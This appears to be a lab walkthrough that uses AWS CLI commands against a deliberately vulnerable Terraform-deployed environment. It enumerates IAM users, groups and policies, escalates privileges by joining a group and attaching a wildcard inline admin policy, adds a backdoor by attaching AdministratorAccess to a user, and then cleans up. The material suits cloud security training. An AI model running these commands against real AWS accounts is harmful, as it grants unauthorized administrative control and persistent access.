# Exploiting AWS IAM

## Introduction

This lab demonstrates how an attacker can leverage AWS Identity and Access Management (IAM) misconfigurations to escalate privileges and maintain persistent access within an AWS environment. We will explore various techniques, including enumerating users and groups, exploiting group policies, and establishing backdoor access.

### Key Concepts:

- **IAM:** AWS's service for managing access to AWS resources.
- **Users:** Individual identities within AWS.
- **Groups:** Collections of users, simplifying permission management.
- **Policies:** Documents that define permissions in AWS.
- **Privilege Escalation:** Gaining higher-level permissions than initially granted.
- **Persistence:** Maintaining access even after initial vulnerabilities are patched.

This lab highlights the importance of proper IAM configuration and the potential consequences of misconfigurations.

---

## What are we going to cover?

We will walk through the process of exploiting IAM weaknesses by:

- Enumerating S3 buckets, users, and groups.
- Escalating privileges by adding a user to a group with excessive permissions.
- Escalating privileges by applying an overly permissive group policy.
- Establishing persistent backdoor access via user policy attachments.
- Cleaning up the environment.

---

## Steps to set up the Lab (Assumed Terraform Deployment)

This lab assumes you have deployed the vulnerable infrastructure using Terraform.

## Steps to attack

### Phase 1: Enumeration

#### Step 1: Configure AWS Profile
```bash
aws configure --profile victim1
```

#### Step 2: List all the S3 buckets
```bash
aws s3 ls --profile victim1
```

#### Step 3: Get caller identity
```bash
aws sts get-caller-identity --profile victim1
```

#### Step 4: List all users
```bash
aws iam list-users --profile victim1
```

#### Step 5: List attached user policies for a specific user
```bash
aws iam list-attached-user-policies --user-name raju --profile victim1
```

#### Step 6: Get policy details
```bash
aws iam get-policy --policy-arn <policy-arn> --profile victim1
```

#### Step 7: Get policy version details
```bash
aws iam get-policy-version --policy-arn <policy-arn> --version-id v1 --profile victim1
```

#### Step 8: List all groups
```bash
aws iam list-groups --profile victim1
```

#### Step 9: Get group details
```bash
aws iam get-group --group-name Sagemaker-users --profile victim1
aws iam get-group --group-name sqs-users --profile victim1
```

#### Step 10: View users in a specific group (Optional)
```bash
aws iam get-group --group-name Sagemaker-users --query "Users[].UserName" --output text --profile victim1
aws iam get-group --group-name sqs-users --query "Users[].UserName" --output text --profile victim1
```

#### Step 11: List attached group policies
```bash
aws iam list-attached-group-policies --group-name Sagemaker-users --profile victim1
aws iam get-policy --policy-arn <policy-arn> --profile victim1
aws iam get-policy-version --policy-arn <policy-arn> --version-id v1 --profile victim1
```
(Repeat for sqs-users group)

### Phase 2: Privilege Escalation - Add User to Group

#### Step 12: Add user to a group
```bash
aws iam add-user-to-group --group-name sqs-users --user-name raju --profile victim1
```

#### Step 13: List S3 buckets after privilege escalation
```bash
aws s3 ls --profile victim1
```

#### Step 14: Get group details after privilege escalation
```bash
aws iam get-group --group-name sqs-users --query "Users[].UserName" --output text --profile victim1
```

### Phase 3: Privilege Escalation - PutGroupPolicy

#### Step 15: Create admin policy JSON file (admin-policy.json)
```bash
nano admin-policy.json
```

**JSON Content:**
```json
{
    "Version": "2012-10-17",
    "Statement": [
        {
            "Effect": "Allow",
            "Action": "*",
            "Resource": "*"
        }
    ]
}
```

#### Step 16: Put inline policy to a group
```bash
aws iam put-group-policy --group-name sqs-users --policy-name hera-pheri-policy --policy-document file://./admin-policy.json --profile victim1
```

#### Step 17: View EC2 instances after privilege escalation
```bash
aws ec2 describe-instances --region <region> --profile victim1
```

#### Step 18: List inline group policies
```bash
aws iam list-group-policies --group-name sqs-users --profile victim1
aws iam get-group-policy --group-name sqs-users --policy-name hera-pheri-policy --profile victim1
```

### Phase 4: Persistence

#### Step 19: Attach user policy for backdoor access
```bash
aws iam attach-user-policy --user-name raju --policy-arn arn:aws:iam::aws:policy/AdministratorAccess --profile victim1
```

#### Step 20: List attached user policies
```bash
aws iam list-attached-user-policies --user-name raju --profile victim1
```

#### Step 21: Get policy names (Optional)
```bash
aws iam list-attached-user-policies --user-name raju --query 'AttachedPolicies[*].PolicyName' --profile victim1
```

### Phase 5: Cleanup

#### Step 22: Delete group policy and remove user
```bash
aws iam delete-group-policy --group-name sqs-users --policy-name hera-pheri-policy --profile victim1
aws iam list-group-policies --group-name sqs-users --profile victim1
aws iam remove-user-from-group --user-name raju --group-name sqs-users --profile victim1
```

#### Step 23: Detach user policy
```bash
aws iam detach-user-policy --user-name raju --policy-arn arn:aws:iam::aws:policy/AdministratorAccess
```

#### Step 24: Terraform Destroy
```bash
terraform destroy --auto-approve
```

---

## Conclusion

This lab demonstrated several techniques for exploiting IAM misconfigurations. Proper IAM configuration, including least privilege principles and regular policy reviews, is crucial for securing AWS environments.

### Clean up

The cleanup steps above are essential to remove any changes made during the lab. Always ensure you clean up your testing environments to avoid unintended access.

**Note:** Replace `<region>` and `<policy-arn>` with actual values in the commands.

